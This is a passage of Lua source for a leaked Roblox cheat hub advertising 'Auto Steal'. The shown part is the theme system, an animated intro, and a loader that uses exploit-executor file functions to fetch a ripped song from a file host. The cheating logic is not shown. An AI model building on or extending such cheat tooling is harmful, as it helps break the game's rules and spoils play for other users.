--- leaked by .gg/spsl
-- clean hub · Auto Steal V1 + V2 · Music Player
local Players=game:GetService("Players")
local RunService=game:GetService("RunService")
local UIS=game:GetService("UserInputService")
local TweenService=game:GetService("TweenService")
local HttpService=game:GetService("HttpService")
local ContentProvider=game:GetService("ContentProvider")
local ReplicatedStorage=game:GetService("ReplicatedStorage")
local LP=Players.LocalPlayer
local Theme={i=1,inv={},cb={},tbls={},list={
	{n="Red",bg=80742689262663},
	{n="Green",h=0.36,bg=84237604773730},
	{n="Purple",h=0.76,bg=136006664240318},
	{n="Pink",h=0.89,bg=82022830369981},
	{n="Blue",h=0.585,bg=77811499283487},
	{n="Black",m=true,bg=100132284868500},
	{n="Xmas",xmas=true,bg=90305950782747},
}}
do
	local fromHSV,floor=Color3.fromHSV,math.floor
	local function key(c)
		return floor(c.R*255+0.5)*65536+floor(c.G*255+0.5)*256+floor(c.B*255+0.5)
	end
	local function off(h,base)
		return(h-base+0.5)%1-0.5
	end
	function Theme.map(o)
		local t=Theme.list[Theme.i]
		local c=o
		if t.h or t.m then
			local h,s,v=o:ToHSV()
			if s>=0.07 and math.abs(off(h,0.985))<0.09 then
				c=t.m and fromHSV(0.62,s*0.06,v*(1-0.12*s))or fromHSV((t.h+off(h,0.985))%1,s,v)
			end
		end
		local k=key(c)
		if Theme.inv[k]==nil then
			Theme.inv[k]=o
		end
		return c
	end
	function Theme.c(r,g,b)
		return Theme.map(Color3.fromRGB(r,g,b))
	end
	function Theme.re(v)
		local o=(Theme.old or Theme.inv)[key(v)]
		if not o then
			local p=Theme.prev or Theme.list[Theme.i]
			local h,s,val=v:ToHSV()
			o=(p.h and s>=0.07 and math.abs(off(h,p.h))<0.08)and fromHSV((h-p.h+0.985)%1,s,val)or v
		end
		return Theme.map(o)
	end
	function Theme.seq(cs)
		local k={}
		for i,p in ipairs(cs.Keypoints)do
			k[i]=ColorSequenceKeypoint.new(p.Time,Theme.re(p.Value))
		end
		return ColorSequence.new(k)
	end
	function Theme.tbl(t)
		local o={}
		for k,v in pairs(t)do
			o[k]=v
			t[k]=Theme.map(v)
		end
		Theme.tbls[t]=o
		return t
	end
	function Theme.bg()
		local t=Theme.list[Theme.i]
		return t.img or"rbxthumb://type=Asset&id="..t.bg.."&w=420&h=420"
	end
	local function hex(h)
		return"#"..Theme.re(Color3.fromHex(h)):ToHex():upper()
	end
	local function one(d)
		if d:IsA("GuiObject")then
			d.BackgroundColor3=Theme.re(d.BackgroundColor3)
			if d:IsA("TextLabel")or d:IsA("TextButton")or d:IsA("TextBox")then
				d.TextColor3=Theme.re(d.TextColor3)
				d.TextStrokeColor3=Theme.re(d.TextStrokeColor3)
				if d.RichText and d.Text:find("#",1,true)then
					d.Text=d.Text:gsub("#(%x%x%x%x%x%x)",hex)
				end
			elseif d:IsA("ImageLabel")or d:IsA("ImageButton")then
				d.ImageColor3=Theme.re(d.ImageColor3)
			end
		elseif d:IsA("UIStroke")then
			d.Color=Theme.re(d.Color)
		elseif d:IsA("UIGradient")then
			d.Color=Theme.seq(d.Color)
		end
	end
	function Theme.paint(root)
		if root then
			pcall(one,root)
			for _,d in ipairs(root:GetDescendants())do
				pcall(one,d)
			end
		end
	end
	function Theme.roots()
		local r={}
		for _,holder in ipairs({LP:FindFirstChildOfClass("PlayerGui"),game:GetService("CoreGui")})do
			pcall(function()
				for _,g in ipairs(holder:GetChildren())do
					if g.Name:sub(1,8)=="CleanHub"then
						r[#r+1]=g
					end
				end
			end)
		end
		local head=LP.Character and LP.Character:FindFirstChild("Head")
		r[#r+1]=head and head:FindFirstChild("CleanHubBB")
		return r
	end
	function Theme.set(i)
		i=math.clamp(math.floor(tonumber(i)or 1),1,#Theme.list)
		Theme.old,Theme.prev,Theme.inv=Theme.inv,Theme.list[Theme.i],{}
		Theme.i=i
		for t,o in pairs(Theme.tbls)do
			for k,v in pairs(o)do
				t[k]=Theme.map(v)
			end
		end
		for _,root in ipairs(Theme.roots())do
			Theme.paint(root)
		end
		Theme.old,Theme.prev=nil,nil
		for _,fn in ipairs(Theme.cb)do
			pcall(fn)
		end
	end
	pcall(function()
		local cfg=HttpService:JSONDecode(readfile("CleanHubSettings_v1.json"))
		Theme.i=math.clamp(math.floor(tonumber(cfg.theme)or 1),1,#Theme.list)
	end)
end
do
	local TS2=game:GetService("TweenService")
	local CG=game:GetService("CoreGui")
	local SS=game:GetService("SoundService")
	local Lighting=game:GetService("Lighting")
	local RunS=game:GetService("RunService")
	local TextS=game:GetService("TextService")
	local ACC=Theme.c(255,34,51)
	local ACC_L=Theme.c(255,200,205)
	local ACC_D=Theme.c(120,0,16)
	local WHITE=Color3.fromRGB(255,255,255)
	local WORDS={"CLEAN","HUB"}
	local XMAS=Theme.list[Theme.i]and Theme.list[Theme.i].xmas==true
	local XGREEN=Color3.fromRGB(40,205,90)
	local XGREEN_L=Color3.fromRGB(190,255,205)
	local XGREEN_D=Color3.fromRGB(0,85,30)
	local XGOLD=Color3.fromRGB(255,212,70)
	local function make(className,parent,props)
		local obj=Instance.new(className)
		for key,value in pairs(props)do
			obj[key]=value
		end
		obj.Parent=parent
		return obj
	end
	local blur=Instance.new("BlurEffect")
	blur.Size=0
	blur.Parent=Lighting
	local ig=Instance.new("ScreenGui")
	ig.Name="CleanHubIntro"
	ig.ResetOnSpawn=false
	ig.IgnoreGuiInset=true
	ig.DisplayOrder=999
	ig.ZIndexBehavior=Enum.ZIndexBehavior.Global
	pcall(function()
		ig.Parent=CG
	end)
	if not ig.Parent then
		ig.Parent=LP:WaitForChild("PlayerGui")
	end
	local snd=Instance.new("Sound")
	snd.SoundId="rbxassetid://9120391824"
	snd.Volume=0.45
	snd.Parent=SS
	local function sfx(id,volume,speed)
		local s=make("Sound",SS,{SoundId=id,Volume=volume,PlaybackSpeed=speed or 1})
		pcall(function()
			s:Play()
		end)
		task.delay(3,function()
			pcall(function()
				s:Destroy()
			end)
		end)
	end
	local SONG={
		url="https://file.garden/algLafWA1jk8WMfK/Life%20Is%20Good%20(feat.%20Drake)_spotdown.org.mp3",
		file="CleanHub_IntroSong.mp3",
		start=24,
		volume=0.8,
		tail=5,
	}
	local song={state="loading",sound=nil,introOver=false}
	for _,old in ipairs(SS:GetChildren())do
		if old.Name=="CleanHubIntroMusic"then
			pcall(function()
				old:Destroy()
			end)
		end
	end
	local function looksLikeAudio(data)
		if type(data)~="string"or#data<20000 then
			return false
		end
		local head=data:sub(1,256):lower()
		return not(head:match("^%s*[<{]")or head:find("<html",1,true)or head:find("<!doctype",1,true))
	end
	local function songAsset()
		local loader=(type(getcustomasset)=="function"and getcustomasset)
			or(type(getsynasset)=="function"and getsynasset)
		if not loader or type(isfile)~="function"then
			return nil
		end
		local cached=false
		pcall(function()
			cached=isfile(SONG.file)==true
		end)
		if not cached then
			if type(writefile)~="function"then
				return nil
			end
			local data
			local okGet,body=pcall(function()
			end)
			if okGet then
				data=body
			end
			if not looksLikeAudio(data)then
				if type(req)=="function"then
					local okReq,res=pcall(req,{Url=SONG.url,Method="GET"})
					if okReq and type(res)=="table"then
						data=res.Body
					end
				end
			end
			if not looksLikeAudio(data)or not pcall(writefile,SONG.file,data)then
				return nil
			end
		end
		local ok,asset=pcall(loader,SONG.file)
		return(ok and type(asset)=="string"and asset~="")and asset or nil
	end
	local function startSong(s)
		pcall(function()
			if s.TimeLength<=0 or s.TimeLength>SONG.start then
				s.TimePosition=SONG.start
			end
			s:Play()
			if s.TimePosition<SONG.start-1 and(s.TimeLength<=0 or s.TimeLength>SONG.start)then
				s.TimePosition=SONG.start
			end
		end)
		pcall(function()
			TS2:Create(s,TweenInfo.new(0.6,Enum.EasingStyle.Sine),{Volume=SONG.volume}):Play()
			TS2:Create(snd,TweenInfo.new(0.4),{Volume=0}):Play()
		end)
	end
	task.spawn(function()
		local asset=songAsset()
		if not asset or song.introOver then
			song.state="failed"
			return
		end
		local s=Instance.new("Sound")
		s.Name="CleanHubIntroMusic"
		s.SoundId=asset
		s.Volume=0
		s.Looped=false
		s.Parent=SS
		song.sound=s
		local deadline=tick()+10
		while not s.IsLoaded and tick()<deadline do
			task.wait(0.05)
		end
		if not s.IsLoaded or song.introOver then
			if not s.IsLoaded and type(delfile)=="function"then
				pcall(delfile,SONG.file)
			end
			song.state="failed"
			song.sound=nil
			pcall(function()
				s:Destroy()
			end)
			return
		end
		startSong(s)
		song.state="playing"
	end)
	local conns={}
	local alive=true
	local introOk,introErr=pcall(function()
		local camera=workspace.CurrentCamera
		local function viewport()
			local vp=camera and camera.ViewportSize
			if not vp or vp.X<10 then
				return Vector2.new(1280,720)
			end
			return vp
		end
		local SW,SH,MID,ROW_H,FS=620,340,140,96,74
		local bg=make("Frame",ig,{
			Size=UDim2.fromScale(1,1),
			BackgroundColor3=Color3.new(0,0,0),
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=100,
		})
		local edges={}
		if XMAS then
			for _,x in ipairs({0,1})do
				local glow=make("Frame",ig,{
					AnchorPoint=Vector2.new(x,0),
					Position=UDim2.fromScale(x,0),
					Size=UDim2.fromScale(0.3,1),
					BackgroundColor3=x==0 and ACC or XGREEN,
					BackgroundTransparency=1,
					BorderSizePixel=0,
					ZIndex=101,
				})
				make("UIGradient",glow,{
					Rotation=0,
					Transparency=NumberSequence.new(x==0 and 0.65 or 1,x==0 and 1 or 0.65),
				})
				edges[#edges+1]=glow
			end
		else
			for _,y in ipairs({0,1})do
				local glow=make("Frame",ig,{
					AnchorPoint=Vector2.new(0,y),
					Position=UDim2.fromScale(0,y),
					Size=UDim2.fromScale(1,0.3),
					BackgroundColor3=ACC,
					BackgroundTransparency=1,
					BorderSizePixel=0,
					ZIndex=101,
				})
				make("UIGradient",glow,{
					Rotation=90,
					Transparency=NumberSequence.new(y==0 and 0.7 or 1,y==0 and 1 or 0.7),
				})
				edges[#edges+1]=glow
			end
		end
		local fx={}
		local vp0=viewport()
		for i=1,30 do
			local line=i<=14
			local f=make("Frame",ig,{
				AnchorPoint=Vector2.new(0.5,0.5),
				BackgroundColor3=XMAS and(line and(i%2==0 and XGREEN or ACC)or WHITE)or((i%3==0)and WHITE or ACC),
				BackgroundTransparency=1,
				BorderSizePixel=0,
				Rotation=line and 0 or 45,
				ZIndex=102,
			})
			if line then
				make("UIGradient",f,{Transparency=NumberSequence.new(0,1)})
			elseif XMAS then
				f.Rotation=0
				make("UICorner",f,{CornerRadius=UDim.new(1,0)})
			end
			fx[i]={f=f,line=line,x=0,y=0,a=0,s=0,len=0,ph=math.random()*6}
		end
		local function respawn(p,vp,first)
			if p.line then
				p.len=120+math.random()*300
				p.s=1300+math.random()*1500
				p.x=first and math.random()*vp.X or vp.X+p.len
				p.y=math.random()*vp.Y
				p.a=0.25+math.random()*0.35
				p.f.Size=UDim2.fromOffset(p.len,math.random(1,2))
			else
				local sz=XMAS and math.random(3,7)or math.random(2,5)
				p.s=35+math.random()*90
				p.x=math.random()*vp.X
				p.y=first and math.random()*vp.Y or(XMAS and-10 or vp.Y+10)
				p.a=0.35+math.random()*0.5
				p.f.Size=UDim2.fromOffset(sz,sz)
			end
		end
		for _,p in ipairs(fx)do
			respawn(p,vp0,true)
		end
		local stage=make("Frame",ig,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromScale(0.5,0.5),
			Size=UDim2.fromOffset(SW,SH),
			BackgroundTransparency=1,
			ZIndex=104,
		})
		local stageScale=make("UIScale",stage,{Scale=math.min(1,(vp0.X-20)/SW,(vp0.Y-20)/SH)})
		local kanji=make("TextLabel",stage,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromOffset(SW/2,MID),
			Size=UDim2.fromOffset(320,320),
			BackgroundTransparency=1,
			Text="清",
			Font=Enum.Font.GothamBlack,
			TextSize=280,
			TextColor3=ACC,
			TextTransparency=1,
			ZIndex=105,
		})
		local kanjiScale=make("UIScale",kanji,{Scale=1.3})
		local tree=nil
		local treeScale=nil
		local ornaments={}
		local treeLights={}
		if XMAS then
			kanji.Text=""
			local TW,TH=230,200
			tree=make("CanvasGroup",stage,{
				AnchorPoint=Vector2.new(0.5,0),
				Position=UDim2.fromOffset(SW/2,MID-136),
				Size=UDim2.fromOffset(TW,TH),
				BackgroundTransparency=1,
				GroupTransparency=1,
				ZIndex=105,
			})
			treeScale=make("UIScale",tree,{Scale=0.6})
			-- estrella (dos cuadrados girados = estrella de 8 puntas)
			for _,rot in ipairs({0,45})do
				local st=make("Frame",tree,{
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.fromOffset(TW/2,16),
					Size=UDim2.fromOffset(20,20),
					Rotation=rot,
					BackgroundColor3=XGOLD,
					BorderSizePixel=0,
					ZIndex=109,
				})
				make("UIStroke",st,{Color=Color3.fromRGB(255,245,180),Thickness=1.5,Transparency=0.2})
			end
			-- capas del arbol
			local ROWS=7
			local ROW_H2=20
			local TOP=28
			for r=1,ROWS do
				local w=30+(r-1)*(170/(ROWS-1))
				local bar=make("Frame",tree,{
					AnchorPoint=Vector2.new(0.5,0),
					Position=UDim2.fromOffset(TW/2,TOP+(r-1)*(ROW_H2-1)),
					Size=UDim2.fromOffset(w,ROW_H2+2),
					BackgroundColor3=WHITE,
					BorderSizePixel=0,
					ZIndex=106,
				})
				make("UICorner",bar,{CornerRadius=UDim.new(1,0)})
				make("UIGradient",bar,{Color=ColorSequence.new({
					ColorSequenceKeypoint.new(0,XGREEN_D),
					ColorSequenceKeypoint.new(0.5,XGREEN),
					ColorSequenceKeypoint.new(1,XGREEN_D),
				})})
				local count=math.max(1,math.floor(w/40))
				for k=1,count do
					local cols={ACC,XGOLD,Color3.fromRGB(80,160,255),WHITE}
					local o=make("Frame",tree,{
						AnchorPoint=Vector2.new(0.5,0.5),
						Position=UDim2.fromOffset(TW/2-w/2+w*(k-0.5)/count+((r%2==0)and 6 or-6),TOP+(r-1)*(ROW_H2-1)+ROW_H2*0.7),
						Size=UDim2.fromOffset(9,9),
						BackgroundColor3=cols[(r+k)%#cols+1],
						BorderSizePixel=0,
						ZIndex=108,
					})
					make("UICorner",o,{CornerRadius=UDim.new(1,0)})
					ornaments[#ornaments+1]={f=o,ph=math.random()*6.28}
				end
			end
			-- tronco
			make("Frame",tree,{
				AnchorPoint=Vector2.new(0.5,0),
				Position=UDim2.fromOffset(TW/2,TOP+ROWS*(ROW_H2-1)+2),
				Size=UDim2.fromOffset(30,24),
				BackgroundColor3=Color3.fromRGB(110,62,30),
				BorderSizePixel=0,
				ZIndex=106,
			})
			-- luces arriba de la pantalla
			local LIGHT_COLS={ACC,XGREEN,XGOLD,Color3.fromRGB(80,160,255)}
			local strip=make("Frame",ig,{
				Size=UDim2.new(1,0,0,26),
				BackgroundTransparency=1,
				ZIndex=103,
			})
			treeLights.wire=make("Frame",strip,{
				Position=UDim2.fromOffset(0,6),
				Size=UDim2.new(1,0,0,2),
				BackgroundColor3=Color3.fromRGB(25,70,30),
				BackgroundTransparency=1,
				BorderSizePixel=0,
				ZIndex=103,
			})
			local N=26
			for k=1,N do
				local b=make("Frame",strip,{
					AnchorPoint=Vector2.new(0.5,0),
					Position=UDim2.new((k-0.5)/N,0,0,6+((k%2==0)and 3 or 0)),
					Size=UDim2.fromOffset(9,12),
					BackgroundColor3=LIGHT_COLS[k%#LIGHT_COLS+1],
					BackgroundTransparency=1,
					BorderSizePixel=0,
					ZIndex=104,
				})
				make("UICorner",b,{CornerRadius=UDim.new(1,0)})
				local st=make("UIStroke",b,{Color=b.BackgroundColor3,Thickness=2,Transparency=1})
				treeLights[#treeLights+1]={f=b,st=st,k=k}
			end
		end
		local halo=make("Frame",stage,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromOffset(SW/2,MID),
			Size=UDim2.fromOffset(640,200),
			BackgroundColor3=ACC,
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=106,
		})
		make("UICorner",halo,{CornerRadius=UDim.new(1,0)})
		make("UIGradient",halo,{Transparency=NumberSequence.new({
			NumberSequenceKeypoint.new(0,1),
			NumberSequenceKeypoint.new(0.5,0),
			NumberSequenceKeypoint.new(1,1),
		})})
		local glint={}
		for i,size in ipairs({{260,2},{2,70},{120,2},{2,120}})do
			local g=make("Frame",stage,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromOffset(SW/2,MID),
				Size=UDim2.fromOffset(0,0),
				Rotation=i>2 and 45 or 0,
				BackgroundColor3=WHITE,
				BorderSizePixel=0,
				ZIndex=117,
			})
			make("UIGradient",g,{Transparency=NumberSequence.new({
				NumberSequenceKeypoint.new(0,1),
				NumberSequenceKeypoint.new(0.5,0),
				NumberSequenceKeypoint.new(1,1),
			}),Rotation=size[1]<size[2]and 90 or 0})
			glint[i]={f=g,size=size}
		end
		local glyphs={}
		local total,GAP,SPACE=0,4,26
		for w,word in ipairs(WORDS)do
			for i=1,#word do
				local ch=word:sub(i,i)
				local width=TextS:GetTextSize(ch,FS,Enum.Font.GothamBlack,Vector2.new(500,500)).X
				glyphs[#glyphs+1]={ch=ch,w=width,x=total,hub=w==2}
				total=total+width+GAP
			end
			if w<#WORDS then
				total=total+SPACE
			end
		end
		total=total-GAP
		local halves={}
		for half=1,2 do
			local clip=make("Frame",stage,{
				Position=UDim2.fromOffset(0,half==1 and 0 or MID),
				Size=UDim2.fromOffset(SW,half==1 and MID or SH-MID),
				BackgroundTransparency=1,
				ClipsDescendants=true,
				ZIndex=110,
			})
			local row=make("Frame",clip,{
				Position=UDim2.fromOffset((SW-total)/2,half==1 and MID-ROW_H/2 or-ROW_H/2),
				Size=UDim2.fromOffset(total,ROW_H),
				BackgroundTransparency=1,
				ZIndex=110,
			})
			halves[half]={clip=clip,letters={}}
			for n,g in ipairs(glyphs)do
				local l=make("TextLabel",row,{
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.fromOffset(g.x+g.w/2,ROW_H/2),
					Size=UDim2.fromOffset(g.w+8,ROW_H),
					BackgroundTransparency=1,
					Text=g.ch,
					Font=Enum.Font.GothamBlack,
					TextSize=FS,
					TextColor3=WHITE,
					TextTransparency=1,
					ZIndex=111,
				})
				local letterSeq=g.hub and ColorSequence.new(ACC_L,ACC)or ColorSequence.new(WHITE,ACC_L)
				local strokeCol=g.hub and ACC_D or Color3.new(0,0,0)
				if XMAS then
					letterSeq=g.hub and ColorSequence.new(XGREEN_L,XGREEN)or ColorSequence.new(WHITE,ACC)
					strokeCol=g.hub and XGREEN_D or Color3.fromRGB(70,0,10)
				end
				make("UIGradient",l,{
					Rotation=90,
					Color=letterSeq,
				})
				local st=make("UIStroke",l,{Color=strokeCol,Thickness=2.5,Transparency=1})
				halves[half].letters[n]={l=l,st=st,sc=make("UIScale",l,{Scale=2.6})}
			end
		end
		local cut=make("Frame",stage,{
			AnchorPoint=Vector2.new(0,0.5),
			Position=UDim2.fromOffset(-40,MID),
			Size=UDim2.fromOffset(0,3),
			BackgroundColor3=WHITE,
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=115,
		})
		local cutGlow=make("UIStroke",cut,{Color=ACC,Thickness=3,Transparency=1})
		make("UIGradient",cut,{Transparency=NumberSequence.new({
			NumberSequenceKeypoint.new(0,1),
			NumberSequenceKeypoint.new(0.15,0),
			NumberSequenceKeypoint.new(0.85,0),
			NumberSequenceKeypoint.new(1,1),
		})})
		local function label(y,size,font,color,text)
			return make("TextLabel",stage,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromOffset(SW/2,y),
				Size=UDim2.fromOffset(440,size+6),
				BackgroundTransparency=1,
				Text=text,
				Font=font,
				TextSize=size,
				TextColor3=color,
				TextTransparency=1,
				MaxVisibleGraphemes=0,
				ZIndex=112,
			})
		end
		local credit=label(MID+70,17,Enum.Font.GothamBlack,WHITE,
			'M A D E   B Y   <font color="#'..ACC_L:ToHex()..'">C R Y</font>')
		credit.RichText=true
		credit.MaxVisibleGraphemes=-1
		local creditStroke=make("UIStroke",credit,{Color=ACC_D,Thickness=1.5,Transparency=1})
		local creditScale=make("UIScale",credit,{Scale=1.8})
		local wings={}
		for side=-1,1,2 do
			local wing=make("Frame",stage,{
				AnchorPoint=Vector2.new(side<0 and 1 or 0,0.5),
				Position=UDim2.fromOffset(SW/2+side*112,MID+70),
				Size=UDim2.fromOffset(0,2),
				BackgroundColor3=(XMAS and side>0)and XGREEN or ACC,
				BorderSizePixel=0,
				BackgroundTransparency=1,
				ZIndex=112,
			})
			make("UIGradient",wing,{Transparency=NumberSequence.new(side<0 and 1 or 0,side<0 and 0 or 1)})
			wings[#wings+1]=wing
		end
		local tag=label(MID+104,12,Enum.Font.GothamBold,XMAS and XGOLD or ACC_L,
			XMAS and"— M E R R Y   X M A S —"or"— T H E   C L E A N E S T   C U T —")
		local hello=label(MID+124,12,Enum.Font.Gotham,Color3.fromRGB(200,200,205),"welcome, "..tostring(LP.DisplayName))
		local barBg=make("Frame",stage,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromOffset(SW/2,MID+152),
			Size=UDim2.fromOffset(300,3),
			BackgroundColor3=Color3.fromRGB(28,28,32),
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=112,
		})
		make("UICorner",barBg,{CornerRadius=UDim.new(1,0)})
		local barFill=make("Frame",barBg,{
			Size=UDim2.fromScale(0,1),
			BackgroundColor3=WHITE,
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=113,
		})
		make("UICorner",barFill,{CornerRadius=UDim.new(1,0)})
		make("UIGradient",barFill,{Color=XMAS and ColorSequence.new({
			ColorSequenceKeypoint.new(0,ACC),
			ColorSequenceKeypoint.new(0.5,XGOLD),
			ColorSequenceKeypoint.new(1,XGREEN),
		})or ColorSequence.new(ACC_D,ACC_L)})
		local barGlow=make("UIStroke",barFill,{Color=ACC,Thickness=2,Transparency=1})
		local barText=label(MID+168,10,Enum.Font.Code,Color3.fromRGB(150,150,158),"")
		barText.MaxVisibleGraphemes=-1
		local flash=make("Frame",ig,{
			Size=UDim2.fromScale(1,1),
			BackgroundColor3=WHITE,
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ZIndex=120,
		})
		task.spawn(function()
			local from=tick()
			while alive and song.state=="loading"and tick()-from<0.6 do
				task.wait()
			end
			if alive and song.state~="playing"then
				pcall(function()
					snd:Play()
				end)
			end
		end)
		local fade,clock,shake=0,0,0
		table.insert(conns,RunS.RenderStepped:Connect(function(dt)
			clock=clock+dt
			local vp=viewport()
			stageScale.Scale=math.min(1,(vp.X-20)/SW,(vp.Y-20)/SH)
			for _,p in ipairs(fx)do
				if p.line then
					p.x=p.x-p.s*dt
					if p.x<-p.len then
						respawn(p,vp)
					end
				elseif XMAS then
					p.y=p.y+p.s*dt
					if p.y>vp.Y+10 then
						respawn(p,vp)
					end
				else
					p.y=p.y-p.s*dt
					if p.y<-10 then
						respawn(p,vp)
					end
				end
				p.f.Position=UDim2.fromOffset(p.line and p.x or p.x+math.sin(clock*2+p.ph)*14,p.y)
				p.f.BackgroundTransparency=1-p.a*fade
			end
			if XMAS then
				for _,o in ipairs(ornaments)do
					o.f.BackgroundTransparency=0.35-0.35*math.sin(clock*4+o.ph)
				end
				local step=math.floor(clock/0.4)
				for _,L in ipairs(treeLights)do
					local lit=(L.k+step)%2==0
					L.f.BackgroundTransparency=1-fade*(lit and 1 or 0.45)
					L.st.Transparency=1-fade*(lit and 0.75 or 0.1)
				end
				if treeLights.wire then
					treeLights.wire.BackgroundTransparency=1-fade*0.85
				end
			end
			if shake>0 then
				shake=math.max(0,shake-dt)
				local m=shake*4
				stage.Position=UDim2.new(0.5,math.random(-10,10)*m,0.5,math.random(-6,6)*m)
			else
				stage.Position=UDim2.fromScale(0.5,0.5)
			end
		end))
		local function tw(obj,t,props,style,dir)
			local tween=TS2:Create(obj,TweenInfo.new(t,style or Enum.EasingStyle.Quint,dir or Enum.EasingDirection.Out),props)
			tween:Play()
			return tween
		end
		local function typeText(lbl,cps)
			local n=utf8.len(lbl.Text)or#lbl.Text
			lbl.TextTransparency=0
			task.spawn(function()
				local t0=tick()
				while alive do
					local shown=math.floor((tick()-t0)*cps)+1
					lbl.MaxVisibleGraphemes=math.min(shown,n)
					if shown>=n then
						break
					end
					task.wait()
				end
				lbl.MaxVisibleGraphemes=-1
			end)
		end
		local function slashAt(x,y,len,rot,thick,life)
			local s=make("Frame",stage,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromOffset(x,y),
				Size=UDim2.fromOffset(0,thick),
				Rotation=rot,
				BackgroundColor3=WHITE,
				BorderSizePixel=0,
				ZIndex=116,
			})
			make("UIStroke",s,{Color=ACC,Thickness=thick*0.8,Transparency=0.2})
			tw(s,life*0.4,{Size=UDim2.fromOffset(len,thick)},Enum.EasingStyle.Quart)
			task.delay(life*0.4,function()
				tw(s,life*0.6,{BackgroundTransparency=1,Size=UDim2.fromOffset(len*1.25,0)})
				task.delay(life*0.6+0.02,function()
					s:Destroy()
				end)
			end)
		end
		sfx("rbxasset://sounds/unsheath.wav",0.7)
		tw(bg,0.4,{BackgroundTransparency=0.04})
		tw(blur,0.4,{Size=20})
		tw(barFill,5.6,{Size=UDim2.fromScale(1,1)},Enum.EasingStyle.Quad,Enum.EasingDirection.InOut)
		task.wait(0.15)
		for _,g in ipairs(glint)do
			tw(g.f,0.35,{Size=UDim2.fromOffset(g.size[1],g.size[2])},Enum.EasingStyle.Back)
			tw(g.f,1.1,{Rotation=g.f.Rotation+90},Enum.EasingStyle.Sine)
		end
		task.wait(0.45)
		for _,g in ipairs(glint)do
			tw(g.f,0.35,{Size=UDim2.fromOffset(0,0),BackgroundTransparency=1},Enum.EasingStyle.Quad,Enum.EasingDirection.In)
		end
		for _,g in ipairs(edges)do
			tw(g,0.6,{BackgroundTransparency=0},Enum.EasingStyle.Sine)
		end
		task.spawn(function()
			local t0=tick()
			while alive and tick()-t0<0.6 do
				fade=(tick()-t0)/0.6
				task.wait()
			end
			fade=1
		end)
		tw(kanji,0.8,{TextTransparency=0.9},Enum.EasingStyle.Sine)
		tw(kanjiScale,5,{Scale=1},Enum.EasingStyle.Sine)
		if tree then
			tw(tree,0.9,{GroupTransparency=0.3},Enum.EasingStyle.Sine)
			tw(treeScale,0.9,{Scale=1},Enum.EasingStyle.Back)
		end
		tw(barBg,0.4,{BackgroundTransparency=0})
		tw(barFill,0.4,{BackgroundTransparency=0})
		tw(barGlow,0.4,{Transparency=0.6})
		tw(barText,0.4,{TextTransparency=0})
		local stepOverride=nil
		task.spawn(function()
			local steps=XMAS and{"hanging the lights","decorating the tree","wrapping presents","loading modules","merry xmas!"}
				or{"unsheathing","sharpening the blade","cutting the lag","loading modules","ready"}
			while alive do
				local p=barFill.Size.X.Scale
				barText.Text=(stepOverride or steps[math.clamp(math.floor(p*4)+1,1,#steps)]).."  "..math.floor(p*100+0.5).."%"
				task.wait(0.05)
			end
		end)
		task.wait(0.4)
		for n,g in ipairs(glyphs)do
			local dir=(n%2==0)and 1 or-1
			for _,h in ipairs(halves)do
				local L=h.letters[n]
				L.l.Rotation=-12*dir
				tw(L.l,0.26,{TextTransparency=0,Rotation=0},Enum.EasingStyle.Back)
				tw(L.st,0.26,{Transparency=0})
				tw(L.sc,0.26,{Scale=1},Enum.EasingStyle.Back)
			end
			slashAt((SW-total)/2+g.x+g.w/2,MID,g.w*2.4,38*dir,2,0.26)
			if n%3==1 then
				sfx("rbxasset://sounds/swordlunge.wav",0.25,1.4)
			end
			task.wait(0.11)
		end
		task.wait(0.35)
		sfx("rbxasset://sounds/swordslash.wav",1,0.9)
		cut.BackgroundTransparency=0
		cutGlow.Transparency=0.15
		tw(cut,0.14,{Size=UDim2.fromOffset(SW+80,3)},Enum.EasingStyle.Quart)
		task.wait(0.1)
		flash.BackgroundTransparency=0.3
		tw(flash,0.45,{BackgroundTransparency=1},Enum.EasingStyle.Quad)
		shake=0.35
		tw(halo,0.25,{BackgroundTransparency=0.86})
		tw(kanji,0.25,{TextTransparency=0.8})
		local split=TweenInfo.new(0.16,Enum.EasingStyle.Quart,Enum.EasingDirection.Out)
		TS2:Create(halves[1].clip,split,{Position=UDim2.fromOffset(-18,-6)}):Play()
		TS2:Create(halves[2].clip,split,{Position=UDim2.fromOffset(18,MID+6)}):Play()
		task.wait(0.5)
		tw(halves[1].clip,0.28,{Position=UDim2.fromOffset(0,0)},Enum.EasingStyle.Back)
		tw(halves[2].clip,0.28,{Position=UDim2.fromOffset(0,MID)},Enum.EasingStyle.Back)
		tw(cut,0.35,{BackgroundTransparency=1,Size=UDim2.fromOffset(SW+80,0)})
		tw(cutGlow,0.35,{Transparency=1})
		tw(halo,0.8,{BackgroundTransparency=0.93},Enum.EasingStyle.Sine)
		task.wait(0.3)
		for _,h in ipairs(halves)do
			for _,L in ipairs(h.letters)do
				L.st.Thickness=4.5
				tw(L.st,0.5,{Thickness=2.5})
			end
		end
		task.wait(0.35)
		sfx("rbxasset://sounds/swordslash.wav",0.75,1.15)
		slashAt(SW/2,MID+70,260,-16,3,0.32)
		task.wait(0.06)
		slashAt(SW/2,MID+70,260,16,3,0.32)
		task.wait(0.08)
		flash.BackgroundTransparency=0.6
		tw(flash,0.3,{BackgroundTransparency=1})
		shake=0.15
		tw(credit,0.3,{TextTransparency=0},Enum.EasingStyle.Quad)
		tw(creditStroke,0.3,{Transparency=0.2})
		tw(creditScale,0.35,{Scale=1},Enum.EasingStyle.Back)
		for _,wing in ipairs(wings)do
			wing.BackgroundTransparency=0
			tw(wing,0.5,{Size=UDim2.fromOffset(150,2)})
		end
		task.wait(0.7)
		typeText(tag,55)
		task.wait(0.6)
		typeText(hello,50)
		local waitFrom=tick()
